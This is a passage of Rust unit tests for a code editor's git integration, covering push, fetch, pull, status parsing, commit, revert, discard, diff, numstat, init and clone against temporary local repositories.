        assert_eq!(before.r#ref, "origin/main");
        assert_eq!(before.ahead, 1);

        // Push → the upstream has the commit and the next status reads a truthful 0/0.
        git_push(repo.path(), None).unwrap();
        let after = git_status(repo.path())
            .unwrap()
            .upstream
            .expect("still tracking");
        assert_eq!(after.ahead, 0);
        assert_eq!(after.behind, 0);
    }

    #[test]
    fn git_push_errors_when_the_branch_has_no_upstream() {
        // No upstream configured → git refuses and the trimmed stderr surfaces as the Err the panel
        // shows (the UI never offers push here — status.upstream is None — but the command stays honest).
        let repo = init_repo();
        repo.write("f.txt", "1\n");
        repo.git(&["add", "f.txt"]);
        repo.git(&["commit", "-m", "c1"]);

        assert!(git_push(repo.path(), None).is_err());
    }

    #[test]
    fn git_push_with_set_upstream_publishes_a_branch_with_no_upstream() {
        // A bare local "remote" — the work repo has no upstream configured yet, the "publish
        // branch" case (mirrors git_push_errors_when_the_branch_has_no_upstream's setup, but this
        // time set_upstream should make the push succeed AND set the tracking ref).
        let remote = TempRepo::new();
        remote.git(&["init", "--bare", "-b", "main"]);
        let remote_path = remote.path();

        let repo = init_repo();
        repo.write("f.txt", "1\n");
        repo.git(&["add", "f.txt"]);
        repo.git(&["commit", "-m", "c1"]);
        repo.git(&["remote", "add", "origin", &remote_path]);

        assert!(
            git_status(repo.path()).unwrap().upstream.is_none(),
            "starts with no upstream configured"
        );

        // A bare push would fail here (no upstream); `set_upstream` publishes the current branch
        // instead (`git push -u origin <branch>`).
        git_push(repo.path(), Some(true)).unwrap();

        let after = git_status(repo.path())
            .unwrap()
            .upstream
            .expect("push -u sets the tracking ref");
        assert_eq!(after.r#ref, "origin/main");
        assert_eq!(after.ahead, 0);
        assert_eq!(after.behind, 0);

        // The remote actually received the commit.
        let remote_head = run_git(&remote_path, &["rev-parse", "main"])
            .unwrap()
            .trim()
            .to_string();
        let local_head = run_git(&repo.path(), &["rev-parse", "HEAD"])
            .unwrap()
            .trim()
            .to_string();
        assert_eq!(remote_head, local_head);
    }

    #[test]
    fn git_push_with_set_upstream_uses_the_sole_remote_when_it_isnt_named_origin() {
        // No remote named `origin` — only `upstream` — the case a hardcoded-`origin` push fails on
        // even though a perfectly good remote is configured (e.g. a folder opened via "Open Folder"
        // whose clone was set up with a different remote name). #1401 code review.
        let remote = TempRepo::new();
        remote.git(&["init", "--bare", "-b", "main"]);
        let remote_path = remote.path();

        let repo = init_repo();
        repo.write("f.txt", "1\n");
        repo.git(&["add", "f.txt"]);
        repo.git(&["commit", "-m", "c1"]);
        repo.git(&["remote", "add", "upstream", &remote_path]);

        git_push(repo.path(), Some(true)).unwrap();

        // The remote actually received the commit...
        let remote_head = run_git(&remote_path, &["rev-parse", "main"])
            .unwrap()
            .trim()
            .to_string();
        let local_head = run_git(&repo.path(), &["rev-parse", "HEAD"])
            .unwrap()
            .trim()
            .to_string();
        assert_eq!(remote_head, local_head);
        // ...and the tracking ref was set against the ACTUAL remote used, not a hardcoded `origin`.
        let tracked = run_git(
            &repo.path(),
            &["rev-parse", "--abbrev-ref", "main@{upstream}"],
        )
        .unwrap()
        .trim()
        .to_string();
        assert_eq!(tracked, "upstream/main");
    }

    #[test]
    fn git_push_with_set_upstream_errors_clearly_with_no_remote_configured() {
        // Zero remotes — resolve_publish_remote must not guess; it returns a clear Err instead of
        // letting a hardcoded `git push -u origin <branch>` fail with a confusing raw git error.
        let repo = init_repo();
        repo.write("f.txt", "1\n");
        repo.git(&["add", "f.txt"]);
        repo.git(&["commit", "-m", "c1"]);

        let err = git_push(repo.path(), Some(true)).unwrap_err();
        assert!(
            err.contains("no remote configured"),
            "unexpected error: {err}"
        );
    }

    #[test]
    fn git_push_with_set_upstream_errors_ambiguously_with_multiple_non_origin_remotes() {
        // Two remotes, neither named `origin` — picking either would be a guess, so this must fail
        // with a clear, distinct message rather than silently choosing one.
        let remote_a = TempRepo::new();
        remote_a.git(&["init", "--bare", "-b", "main"]);
        let remote_b = TempRepo::new();
        remote_b.git(&["init", "--bare", "-b", "main"]);

        let repo = init_repo();
        repo.write("f.txt", "1\n");
        repo.git(&["add", "f.txt"]);
        repo.git(&["commit", "-m", "c1"]);
        repo.git(&["remote", "add", "a", &remote_a.path()]);
        repo.git(&["remote", "add", "b", &remote_b.path()]);

        let err = git_push(repo.path(), Some(true)).unwrap_err();
        assert!(err.contains("multiple remotes"), "unexpected error: {err}");
    }

    #[test]
    fn git_push_with_set_upstream_errors_clearly_on_a_detached_head() {
        // `rev-parse --abbrev-ref HEAD` returns the literal "HEAD" (not a real branch) in detached
        // HEAD state — publishing from there must fail with a clear message rather than attempting
        // (and confusingly failing) `git push -u origin HEAD`. #1401 code review.
        let remote = TempRepo::new();
        remote.git(&["init", "--bare", "-b", "main"]);
        let remote_path = remote.path();

        let repo = init_repo();
        repo.write("f.txt", "1\n");
        repo.git(&["add", "f.txt"]);
        repo.git(&["commit", "-m", "c1"]);
        repo.git(&["remote", "add", "origin", &remote_path]);
        let sha = run_git(&repo.path(), &["rev-parse", "HEAD"])
            .unwrap()
            .trim()
            .to_string();
        repo.git(&["checkout", &sha]);

        let err = git_push(repo.path(), Some(true)).unwrap_err();
        assert!(err.contains("detached HEAD"), "unexpected error: {err}");
    }

    #[test]
    fn git_fetch_updates_the_remote_tracking_ref_without_touching_the_worktree() {
        // A bare "remote" plus a work repo that pushes the first commit to it.
        let remote = TempRepo::new();
        remote.git(&["init", "--bare", "-b", "main"]);
        let remote_path = remote.path();

        let origin = init_repo();
        origin.write("f.txt", "1\n");
        origin.git(&["add", "f.txt"]);
        origin.git(&["commit", "-m", "c1"]);
        origin.git(&["remote", "add", "origin", &remote_path]);
        origin.git(&["push", "-u", "origin", "main"]);

        // Clone the remote — this is the repo under test, currently in sync with origin/main.
        let parent = TempRepo::new();
        let clone_dir = git_clone(
            remote_path.clone(),
            parent.path(),
            Some("clone".to_string()),
        )
        .unwrap();
        // `git clone` doesn't inherit `init_repo`'s autocrlf pin, so a Windows runner's
        // `core.autocrlf=true` default checks out the file with CRLF. Flipping the config alone
        // doesn't retroactively rewrite an already-checked-out file — it only changes what future
        // checkouts do — so without a fresh checkout the working tree keeps its literal CRLF bytes
        // while the index still holds the LF blob, which `--reset --hard` re-normalizes under the
        // new (now-disabled) setting; skipping this step also makes `--ff-only` pull wrongly see
        // "local changes" (CRLF vs LF) and abort.
        run_git(&clone_dir, &["config", "core.autocrlf", "false"]).unwrap();
        run_git(&clone_dir, &["reset", "--hard"]).unwrap();

        // Advance the remote past the clone with a second commit pushed from `origin`.
        origin.write("f.txt", "2\n");
        origin.git(&["add", "f.txt"]);
        origin.git(&["commit", "-m", "c2"]);
        origin.git(&["push", "origin", "main"]);
        let remote_head = run_git(&remote_path, &["rev-parse", "main"])
            .unwrap()
            .trim()
            .to_string();

        // Before fetching, the clone's remote-tracking ref is still the stale first commit.
        let stale = run_git(&clone_dir, &["rev-parse", "origin/main"])
            .unwrap()
            .trim()
            .to_string();
        assert_ne!(stale, remote_head, "remote-tracking ref starts stale");

        git_fetch(clone_dir.clone()).unwrap();

        // Fetch catches the remote-tracking ref up to the remote's tip...
        let fresh = run_git(&clone_dir, &["rev-parse", "origin/main"])
            .unwrap()
            .trim()
            .to_string();
        assert_eq!(fresh, remote_head, "fetch updates the remote-tracking ref");

        // ...but never touches the checked-out branch or worktree: same content, same local HEAD.
        let contents =
            std::fs::read_to_string(std::path::Path::new(&clone_dir).join("f.txt")).unwrap();
        assert_eq!(contents, "1\n", "fetch never touches the worktree");
        let local_head = run_git(&clone_dir, &["rev-parse", "main"])
            .unwrap()
            .trim()
            .to_string();
        assert_ne!(
            local_head, remote_head,
            "local branch stays exactly where it was"
        );
    }

    #[test]
    fn git_pull_fast_forwards_a_behind_clone() {
        // A bare "remote" plus a work repo that pushes the first commit to it.
        let remote = TempRepo::new();
        remote.git(&["init", "--bare", "-b", "main"]);
        let remote_path = remote.path();

        let origin = init_repo();
        origin.write("f.txt", "1\n");
        origin.git(&["add", "f.txt"]);
        origin.git(&["commit", "-m", "c1"]);
        origin.git(&["remote", "add", "origin", &remote_path]);
        origin.git(&["push", "-u", "origin", "main"]);

        // Clone the remote — this is the repo under test, currently in sync with origin/main.
        let parent = TempRepo::new();
        let clone_dir = git_clone(
            remote_path.clone(),
            parent.path(),
            Some("clone".to_string()),
        )
        .unwrap();
        // `git clone` doesn't inherit `init_repo`'s autocrlf pin, so a Windows runner's
        // `core.autocrlf=true` default checks out the file with CRLF. Flipping the config alone
        // doesn't retroactively rewrite an already-checked-out file — it only changes what future
        // checkouts do — so without a fresh checkout the working tree keeps its literal CRLF bytes
        // while the index still holds the LF blob, which `--reset --hard` re-normalizes under the
        // new (now-disabled) setting; skipping this step also makes `--ff-only` pull wrongly see
        // "local changes" (CRLF vs LF) and abort.
        run_git(&clone_dir, &["config", "core.autocrlf", "false"]).unwrap();
        run_git(&clone_dir, &["reset", "--hard"]).unwrap();

        // Advance the remote past the clone with a second commit pushed from `origin`.
        origin.write("f.txt", "2\n");
        origin.git(&["add", "f.txt"]);
        origin.git(&["commit", "-m", "c2"]);
        origin.git(&["push", "origin", "main"]);

        git_pull(clone_dir.clone()).unwrap();

        let contents =
            std::fs::read_to_string(std::path::Path::new(&clone_dir).join("f.txt")).unwrap();
        assert_eq!(
            contents, "2\n",
            "pull fast-forwards the worktree to the remote's tip"
        );
    }

    #[test]
    fn git_pull_errors_on_divergent_histories() {
        // A bare "remote" plus a work repo that pushes the first commit to it.
        let remote = TempRepo::new();
        remote.git(&["init", "--bare", "-b", "main"]);
        let remote_path = remote.path();

        let origin = init_repo();
        origin.write("f.txt", "1\n");
        origin.git(&["add", "f.txt"]);
        origin.git(&["commit", "-m", "c1"]);
        origin.git(&["remote", "add", "origin", &remote_path]);
        origin.git(&["push", "-u", "origin", "main"]);

        // Clone the remote — this is the repo under test.
        let parent = TempRepo::new();
        let clone_dir = git_clone(
            remote_path.clone(),
            parent.path(),
            Some("clone".to_string()),
        )
        .unwrap();
        // `git clone` doesn't carry over a local identity, and the clone needs to make its own
        // commit below — give it the same throwaway identity `init_repo` seeds.
        let clone = TempRepo {
            dir: std::path::PathBuf::from(&clone_dir),
        };
        clone.git(&["config", "user.email", "t@e.st"]);
        clone.git(&["config", "user.name", "Tester"]);
        clone.git(&["config", "commit.gpgsign", "false"]);

        // The remote gains a commit the clone doesn't have...
        origin.write("f.txt", "2\n");
        origin.git(&["add", "f.txt"]);
        origin.git(&["commit", "-m", "c2"]);
        origin.git(&["push", "origin", "main"]);

        // ...while the clone independently gains a DIFFERENT commit of its own: the histories
        // diverge, so a `--ff-only` pull can't reconcile them without a merge/rebase.
        clone.write("g.txt", "local\n");
        clone.git(&["add", "g.txt"]);
        clone.git(&["commit", "-m", "local-only"]);

        assert!(git_pull(clone_dir).is_err());
    }

    #[test]
    fn git_status_reports_a_both_areas_file_twice() {
        let repo = init_repo();
        repo.write("b.txt", "1\n");
        repo.git(&["add", "b.txt"]);
        repo.git(&["commit", "-m", "base"]);

        // Stage a change, then change it again in the worktree → modified in BOTH areas.
        repo.write("b.txt", "2\n");
        repo.git(&["add", "b.txt"]);
        repo.write("b.txt", "3\n");

        let status = git_status(repo.path()).unwrap();

        // The single porcelain `1 MM ... b.txt` row expands to two GitFiles so the panel can group
        // them into Staged Changes / Changes by the flag alone.
        assert!(
            has_file(&status.files, "b.txt", true, "modified"),
            "{:?}",
            status.files
        );
        assert!(
            has_file(&status.files, "b.txt", false, "modified"),
            "{:?}",
            status.files
        );
    }

    #[test]
    fn git_status_reports_non_ascii_paths_verbatim_and_pathspecs_round_trip() {
        let repo = init_repo();
        repo.write("crème.koi", "one\n");
        repo.git(&["add", "crème.koi"]);
        repo.git(&["commit", "-m", "base"]);

        // Modify the tracked non-ASCII file and add an untracked one, both with non-ASCII names —
        // porcelain v2 without `-z` would C-quote both (`core.quotePath` defaults to true).
        repo.write("crème.koi", "two\n");
        repo.write("naïve café.txt", "y\n");

        let status = git_status(repo.path()).unwrap();

        assert!(
            has_file(&status.files, "crème.koi", false, "modified"),
            "{:?}",
            status.files
        );
        assert!(
            has_file(&status.files, "naïve café.txt", false, "untracked"),
            "{:?}",
            status.files
        );
        for f in &status.files {
            assert!(
                !f.rel_path.starts_with('"'),
                "relPath still C-quoted: {:?}",
                f.rel_path
            );
        }

        // Feed git_status's OWN returned relPath back into git as a pathspec — the actual round
        // trip the panel performs — rather than a hardcoded literal, so a future regression that
        // quotes only the relPath (leaving the literal correct) would still be caught here.
        let modified = status
            .files
            .iter()
            .find(|f| f.rel_path == "crème.koi" && !f.staged)
            .expect("crème.koi is present as an unstaged modification")
            .rel_path
            .clone();
        let untracked = status
            .files
            .iter()
            .find(|f| f.rel_path == "naïve café.txt")
            .expect("naïve café.txt is present as untracked")
            .rel_path
            .clone();
        assert!(git_stage(repo.path(), vec![modified.clone()]).is_ok());
        assert!(git_diff(repo.path(), modified, true).is_ok());
        assert!(git_discard(repo.path(), Vec::new(), vec![untracked]).is_ok());
    }

    #[test]
    fn git_status_parses_a_rename_entry_with_z_and_consumes_the_orig_path() {
        let repo = init_repo();
        repo.write("crème.koi", "one\n");
        repo.write("other.txt", "x\n");
        repo.git(&["add", "crème.koi", "other.txt"]);
        repo.git(&["commit", "-m", "base"]);

        // Stage a rename of the non-ASCII file, and leave another file untracked so the record
        // FOLLOWING the rename in the porcelain output also has to parse correctly — proving the
        // orig-path token (with `-z`, its own NUL-separated field) is consumed and not misread as
        // the start of the next record.
        repo.git(&["mv", "crème.koi", "brûlée.koi"]);
        repo.write("zz-untracked.txt", "z\n");

        let status = git_status(repo.path()).unwrap();

        assert!(
            has_file(&status.files, "brûlée.koi", true, "renamed"),
            "{:?}",
            status.files
        );
        assert!(
            !status.files.iter().any(|f| f.rel_path == "crème.koi"),
            "original path leaked as its own entry: {:?}",
            status.files
        );
        assert!(
            has_file(&status.files, "zz-untracked.txt", false, "untracked"),
            "record after rename mis-parsed: {:?}",
            status.files
        );
    }

    #[test]
    fn git_log_returns_commits_newest_first_and_scopes_to_a_path() {
        let repo = init_repo();
        repo.write("a.txt", "a1\n");
        repo.git(&["add", "a.txt"]);
        repo.git(&["commit", "-m", "first"]);
        repo.write("b.txt", "b1\n");
        repo.git(&["add", "b.txt"]);
        repo.git(&["commit", "-m", "second"]);

        let all = git_log(repo.path(), None).unwrap();
        assert_eq!(all.len(), 2);
        // Newest first.
        assert_eq!(all[0].message, "second");
        assert_eq!(all[1].message, "first");
        assert_eq!(all[0].author, "Tester");
        assert_eq!(all[0].sha.len(), 40);
        assert!(all[0].date.starts_with("20"), "ISO date: {}", all[0].date);

        // Scoped to a single path → only the commit that touched it.
        let only_a = git_log(repo.path(), Some("a.txt".to_string())).unwrap();
        assert_eq!(only_a.len(), 1);
        assert_eq!(only_a[0].message, "first");
    }

    #[test]
    fn git_commit_creates_a_commit_from_the_staged_area() {
        let repo = init_repo();
        repo.write("c.txt", "hello\n");
        git_stage(repo.path(), vec!["c.txt".to_string()]).unwrap();

        git_commit(repo.path(), "add c".to_string(), None).unwrap();

        let log = git_log(repo.path(), None).unwrap();
        assert_eq!(log.len(), 1);
        assert_eq!(log[0].message, "add c");
        // Nothing left to commit afterwards.
        assert!(git_status(repo.path()).unwrap().files.is_empty());
    }

    #[test]
    fn git_commit_amend_rewrites_the_tip_message_keeping_the_same_parent() {
        let repo = init_repo();
        repo.write("a.txt", "base\n");
        repo.git(&["add", "a.txt"]);
        repo.git(&["commit", "-m", "base"]);
        let base_sha = git_log(repo.path(), None).unwrap()[0].sha.clone();

        repo.write("b.txt", "tip\n");
        repo.git(&["add", "b.txt"]);
        repo.git(&["commit", "-m", "tip original"]);

        git_commit(repo.path(), "tip amended".to_string(), Some(true)).unwrap();

        let log = git_log(repo.path(), None).unwrap();
        assert_eq!(
            log.len(),
            2,
            "amend replaces the tip commit, it doesn't add a new one"
        );
        assert_eq!(log[0].message, "tip amended");
        let parent = run_git(&repo.path(), &["rev-parse", "HEAD^"])
            .unwrap()
            .trim()
            .to_string();
        assert_eq!(parent, base_sha, "amend keeps the same parent commit");
    }

    #[test]
    fn git_commit_amend_with_an_empty_message_reuses_the_previous_message() {
        let repo = init_repo();
        repo.write("a.txt", "one\n");
        repo.git(&["add", "a.txt"]);
        repo.git(&["commit", "-m", "original message"]);

        // Stage an additional change, then amend with an EMPTY message: `--no-edit` reuses the
        // previous message while the new staged content joins the tip commit.
        repo.write("b.txt", "two\n");
        git_stage(repo.path(), vec!["b.txt".to_string()]).unwrap();
        git_commit(repo.path(), String::new(), Some(true)).unwrap();

        let log = git_log(repo.path(), None).unwrap();
        assert_eq!(
            log.len(),
            1,
            "amend still replaces the tip, not a new commit"
        );
        assert_eq!(log[0].message, "original message");
        assert!(
            git_status(repo.path()).unwrap().files.is_empty(),
            "the staged content joined the amended commit"
        );
    }

    #[test]
    fn git_revert_records_a_forward_commit_that_undoes_the_target() {
        let repo = init_repo();
        // Base commit, then a commit that adds a line we will revert.
        repo.write("f.txt", "base\n");
        repo.git(&["add", "f.txt"]);
        repo.git(&["commit", "-m", "base"]);
        repo.write("f.txt", "base\nadded\n");
        repo.git(&["add", "f.txt"]);
        repo.git(&["commit", "-m", "add a line"]);

        let head = git_log(repo.path(), None).unwrap()[0].sha.clone();
        git_revert(repo.path(), head).unwrap();

        // A revert is a FORWARD commit (not a history rewrite): a third commit lands on top…
        let log = git_log(repo.path(), None).unwrap();
        assert_eq!(log.len(), 3);
        assert!(
            log[0].message.starts_with("Revert"),
            "revert message: {}",
            log[0].message
        );
        // …the working file is back to the base content…
        let content = std::fs::read_to_string(repo.dir.join("f.txt")).unwrap();
        assert_eq!(content, "base\n");
        // …and the tree is clean afterwards (the revert committed, nothing left pending).
        assert!(git_status(repo.path()).unwrap().files.is_empty());
    }

    #[test]
    fn git_revert_errors_on_a_non_git_dir() {
        let plain = TempRepo::new();
        assert!(git_revert(plain.path(), "deadbeef".to_string()).is_err());
    }

    #[test]
    fn git_stage_and_unstage_move_a_file_between_areas() {
        let repo = init_repo();
        repo.write("e.txt", "1\n");
        repo.git(&["add", "e.txt"]);
        repo.git(&["commit", "-m", "base"]);

        // Modify, then stage it → it shows as a staged modification.
        repo.write("e.txt", "2\n");
        git_stage(repo.path(), vec!["e.txt".to_string()]).unwrap();
        let staged = git_status(repo.path()).unwrap();
        assert!(
            has_file(&staged.files, "e.txt", true, "modified"),
            "{:?}",
            staged.files
        );
        assert!(!has_file(&staged.files, "e.txt", false, "modified"));

        // Unstage it → it moves back to the worktree (unstaged) area.
        git_unstage(repo.path(), vec!["e.txt".to_string()]).unwrap();
        let unstaged = git_status(repo.path()).unwrap();
        assert!(
            has_file(&unstaged.files, "e.txt", false, "modified"),
            "{:?}",
            unstaged.files
        );
        assert!(!has_file(&unstaged.files, "e.txt", true, "modified"));
    }

    #[test]
    fn git_discard_reverts_a_tracked_file_and_removes_an_untracked_one() {
        let repo = init_repo();
        repo.write("t.txt", "base\n");
        repo.write("keep.txt", "keep-base\n");
        repo.git(&["add", "t.txt", "keep.txt"]);
        repo.git(&["commit", "-m", "base"]);

        // A worktree edit on a tracked file, a brand-new untracked file, and an UNLISTED edit that
        // the discard must leave alone (deleting too much is the worst failure mode here).
        repo.write("t.txt", "edited\n");
        repo.write("u.txt", "scratch\n");
        repo.write("keep.txt", "keep-edited\n");
        let before = git_status(repo.path()).unwrap();
        assert!(
            has_file(&before.files, "t.txt", false, "modified"),
            "{:?}",
            before.files
        );
        assert!(
            has_file(&before.files, "u.txt", false, "untracked"),
            "{:?}",
            before.files
        );

        // One mixed call handles both kinds — exactly what a group Discard-all sends: the caller
        // supplies the tracked/untracked split (the panel knows each row's status).
        git_discard(
            repo.path(),
            vec!["t.txt".to_string()],
            vec!["u.txt".to_string()],
        )
        .unwrap();

        // The tracked file is reverted to its committed content…
        assert_eq!(
            std::fs::read_to_string(repo.dir.join("t.txt")).unwrap(),
            "base\n"
        );
        // …the untracked file is deleted from disk…
        assert!(!repo.dir.join("u.txt").exists());
        // …and the unlisted file keeps its edit (still modified on the next status).
        assert_eq!(
            std::fs::read_to_string(repo.dir.join("keep.txt")).unwrap(),
            "keep-edited\n"
        );
        let after = git_status(repo.path()).unwrap();
        assert!(
            has_file(&after.files, "keep.txt", false, "modified"),
            "{:?}",
            after.files
        );
        assert!(!has_file(&after.files, "t.txt", false, "modified"));
        assert!(!has_file(&after.files, "u.txt", false, "untracked"));
    }

    #[test]
    fn git_discard_reverts_only_the_worktree_delta_of_a_partially_staged_file() {
        let repo = init_repo();
        repo.write("p.txt", "1\n");
        repo.git(&["add", "p.txt"]);
        repo.git(&["commit", "-m", "base"]);

        // Stage one change, then edit again → modified in BOTH areas.
        repo.write("p.txt", "2\n");
        repo.git(&["add", "p.txt"]);
        repo.write("p.txt", "3\n");

        // The partially-staged file is TRACKED, so the panel sends it in the tracked bucket.
        git_discard(repo.path(), vec!["p.txt".to_string()], vec![]).unwrap();

        // The worktree reverts to the INDEX content (the staged "2"), never all the way to HEAD's "1"…
        assert_eq!(
            std::fs::read_to_string(repo.dir.join("p.txt")).unwrap(),
            "2\n"
        );
        // …so the staged copy survives, and only the worktree row is gone.
        let status = git_status(repo.path()).unwrap();
        assert!(
            has_file(&status.files, "p.txt", true, "modified"),
            "{:?}",
            status.files
        );
        assert!(
            !has_file(&status.files, "p.txt", false, "modified"),
            "{:?}",
            status.files
        );
    }

    #[test]
    fn git_discard_removes_an_untracked_directory_row() {
        let repo = init_repo();
        repo.write("t.txt", "base\n");
        repo.git(&["add", "t.txt"]);
        repo.git(&["commit", "-m", "base"]);

        // An entirely-untracked directory and an unlisted untracked file that must survive.
        repo.write("scratch/inner.txt", "new\n");
        repo.write("u.txt", "scratch\n");

        // Porcelain collapses the untracked directory into one `scratch/` entry.
        let before = git_status(repo.path()).unwrap();
        assert!(
            has_file(&before.files, "scratch/", false, "untracked"),
            "{:?}",
            before.files
        );
        assert!(
            has_file(&before.files, "u.txt", false, "untracked"),
            "{:?}",
            before.files
        );

        git_discard(repo.path(), vec![], vec!["scratch/".to_string()]).unwrap();

        // The directory is gone from disk…
        assert!(!repo.dir.join("scratch").exists());
        // …and the unlisted untracked file was never touched.
        assert!(repo.dir.join("u.txt").exists());
        let after = git_status(repo.path()).unwrap();
        assert!(
            !has_file(&after.files, "scratch/", false, "untracked"),
            "{:?}",
            after.files
        );
        assert!(
            has_file(&after.files, "u.txt", false, "untracked"),
            "{:?}",
            after.files
        );
    }

    #[test]
    fn git_discard_with_no_paths_is_a_no_op_and_errors_on_a_non_git_dir() {
        // An empty-total call is a defensive no-op — it must not shell out to a bare `git clean`/
        // `restore` (unscoped, those would touch the whole tree), so it succeeds even outside a repo.
        let plain = TempRepo::new();
        assert!(git_discard(plain.path(), vec![], vec![]).is_ok());
        // With paths in EITHER bucket, a non-repo dir surfaces git's error like every other git_* command.
        assert!(git_discard(plain.path(), vec!["x.txt".to_string()], vec![]).is_err());
        assert!(git_discard(plain.path(), vec![], vec!["x.txt".to_string()]).is_err());
    }

    #[test]
    fn git_branches_lists_local_branches() {
        let repo = init_repo();
        repo.write("f.txt", "x\n");
        repo.git(&["add", "f.txt"]);
        repo.git(&["commit", "-m", "base"]);
        repo.git(&["branch", "feature"]);

        let branches = git_branches(repo.path()).unwrap();
        assert!(branches.contains(&"main".to_string()), "{branches:?}");
        assert!(branches.contains(&"feature".to_string()), "{branches:?}");
    }

    #[test]
    fn git_checkout_switches_the_current_branch() {
        let repo = init_repo();
        repo.write("g.txt", "x\n");
        repo.git(&["add", "g.txt"]);
        repo.git(&["commit", "-m", "base"]);
        repo.git(&["branch", "feature"]);

        git_checkout(repo.path(), "feature".to_string()).unwrap();
        assert_eq!(git_status(repo.path()).unwrap().branch, "feature");
    }

    #[test]
    fn git_diff_returns_a_unified_diff_for_a_modified_file() {
        let repo = init_repo();
        repo.write("h.txt", "line1\n");
        repo.git(&["add", "h.txt"]);
        repo.git(&["commit", "-m", "base"]);
        repo.write("h.txt", "line1\nline2\n");

        // Worktree diff is non-empty and shows the added line.
        let worktree = git_diff(repo.path(), "h.txt".to_string(), false).unwrap();
        assert!(
            worktree.contains("@@"),
            "expected a hunk header: {worktree}"
        );
        assert!(worktree.contains("+line2"), "{worktree}");

        // Once staged, the change shows under --cached and the worktree diff goes empty.
        git_stage(repo.path(), vec!["h.txt".to_string()]).unwrap();
        let cached = git_diff(repo.path(), "h.txt".to_string(), true).unwrap();
        assert!(cached.contains("+line2"), "{cached}");
        assert!(git_diff(repo.path(), "h.txt".to_string(), false)
            .unwrap()
            .is_empty());
    }

    #[test]
    fn git_numstat_reports_worktree_and_staged_counts_with_null_for_binary() {
        let repo = init_repo();
        // Base: a text file and a binary blob (a NUL byte makes git treat it as binary).
        repo.write("text.txt", "l1\nl2\n");
        std::fs::write(repo.dir.join("blob.bin"), [0u8, 1, 2, 3, 0, 9]).unwrap();
        repo.git(&["add", "text.txt", "blob.bin"]);
        repo.git(&["commit", "-m", "base"]);

        // An UNSTAGED text edit (+2/−0), an UNSTAGED binary edit (numstat prints `-`/`-`), and a
        // STAGED new file (+3/−0) — one entry per (path, area).
        repo.write("text.txt", "l1\nl2\nl3\nl4\n");
        std::fs::write(repo.dir.join("blob.bin"), [0u8, 1, 2, 3, 0, 9, 42, 7]).unwrap();
        repo.write("staged.txt", "a\nb\nc\n");
        repo.git(&["add", "staged.txt"]);

        let entries = git_numstat(repo.path()).unwrap();

        // Worktree text change → non-null counts, staged=false.
        let text = entries
            .iter()
            .find(|e| e.rel_path == "text.txt" && !e.staged)
            .unwrap_or_else(|| panic!("expected a text.txt worktree entry: {entries:?}"));
        assert_eq!(text.added, Some(2));
        assert_eq!(text.removed, Some(0));

        // Worktree binary change → null counts (never a bogus number), staged=false.
        let blob = entries
            .iter()
            .find(|e| e.rel_path == "blob.bin" && !e.staged)
            .unwrap_or_else(|| panic!("expected a blob.bin worktree entry: {entries:?}"));
        assert_eq!(blob.added, None);
        assert_eq!(blob.removed, None);

        // Staged addition → real counts, staged=true.
        let staged = entries
            .iter()
            .find(|e| e.rel_path == "staged.txt" && e.staged)
            .unwrap_or_else(|| panic!("expected a staged.txt staged entry: {entries:?}"));
        assert_eq!(staged.added, Some(3));
        assert_eq!(staged.removed, Some(0));
    }

    #[test]
    fn git_numstat_maps_a_staged_rename_to_the_new_path() {
        let repo = init_repo();
        repo.write("old-name.txt", "one\ntwo\nthree\n");
        repo.git(&["add", "old-name.txt"]);
        repo.git(&["commit", "-m", "base"]);

        // A pure staged rename: `git diff --cached --numstat` reports the path as `old => new`
        // (or the `{old => new}` brace form) — the entry must be keyed by the NEW path so it joins
        // git_status, which reports the new path.
        repo.git(&["mv", "old-name.txt", "new-name.txt"]);

        let entries = git_numstat(repo.path()).unwrap();

        let renamed = entries
            .iter()
            .find(|e| e.rel_path == "new-name.txt" && e.staged)
            .unwrap_or_else(|| panic!("expected a new-name.txt staged entry: {entries:?}"));
        // A content-preserving rename is 0/0 churn.
        assert_eq!(renamed.added, Some(0));
        assert_eq!(renamed.removed, Some(0));
        // The raw `old => new` arrow must never leak into a key.
        assert!(
            !entries.iter().any(|e| e.rel_path.contains("=>")),
            "{entries:?}"
        );
    }

    #[test]
    fn git_commands_error_on_a_non_git_dir() {
        // A directory that was never `git init`-ed yields Err from every read command.
        let plain = TempRepo::new();
        assert!(git_status(plain.path()).is_err());
        assert!(git_log(plain.path(), None).is_err());
        assert!(git_branches(plain.path()).is_err());
        assert!(git_diff(plain.path(), "anything.txt".to_string(), false).is_err());
        assert!(git_numstat(plain.path()).is_err());
    }

    #[test]
    fn git_init_turns_a_plain_folder_into_a_work_tree() {
        // A plain (never `git init`-ed) folder isn't a work tree yet...
        let plain = TempRepo::new();
        assert!(
            git_status(plain.path()).is_err(),
            "plain folder must not be a work tree"
        );

        // ...but is, once `git_init` has run against it.
        git_init(plain.path()).unwrap();
        assert!(
            !git_status(plain.path()).unwrap().branch.is_empty(),
            "status now reports a branch"
        );
    }

    #[test]
    fn git_clone_copies_a_source_repo_into_a_fresh_parent() {
        // A source repo with one commit (cloning an unborn/empty repo warns but still succeeds;
        // a commit makes the assertion meaningful and matches the real "clone a project" flow).
        let source = init_repo();
        source.write("readme.txt", "hello\n");
        source.git(&["add", "readme.txt"]);
        source.git(&["commit", "-m", "init"]);

        // Clone by an explicit name into a fresh parent dir (local path url — offline, no network).
        let parent = TempRepo::new();
        let dest = git_clone(source.path(), parent.path(), Some("cloned".to_string())).unwrap();

        let dest_path = std::path::Path::new(&dest);
        assert!(
            dest_path.ends_with("cloned"),
            "returns the clone path: {dest}"
        );
        assert!(dest_path.exists(), "the clone dir exists: {dest}");
        assert!(
            dest_path.join(".git").exists(),
            "and is a work tree: {dest}"
        );

        // With no explicit name, the dir is derived from the url's last path segment.
        let parent2 = TempRepo::new();
        let derived = git_clone(source.path(), parent2.path(), None).unwrap();
        let expected = std::path::Path::new(&source.path())
            .file_name()
            .unwrap()
            .to_string_lossy()
            .into_owned();
        let derived_path = std::path::Path::new(&derived);
        assert!(
            derived_path.ends_with(&expected),
            "derived name is the source's last segment: {derived}"
        );
        assert!(
            derived_path.join(".git").exists(),
            "derived clone is a work tree: {derived}"
        );
    }

    #[test]
    fn git_clone_rejects_a_traversing_dir_name_and_a_bogus_url() {
        let source = init_repo();
        source.write("r.txt", "x\n");
        source.git(&["add", "r.txt"]);
        source.git(&["commit", "-m", "init"]);
        let parent = TempRepo::new();

        // A dir name that could escape the parent is rejected before git runs (offline, fast).
        assert!(git_clone(source.path(), parent.path(), Some("a/b".to_string())).is_err());
        assert!(git_clone(source.path(), parent.path(), Some("..".to_string())).is_err());
        assert!(git_clone(source.path(), parent.path(), Some(String::new())).is_err());

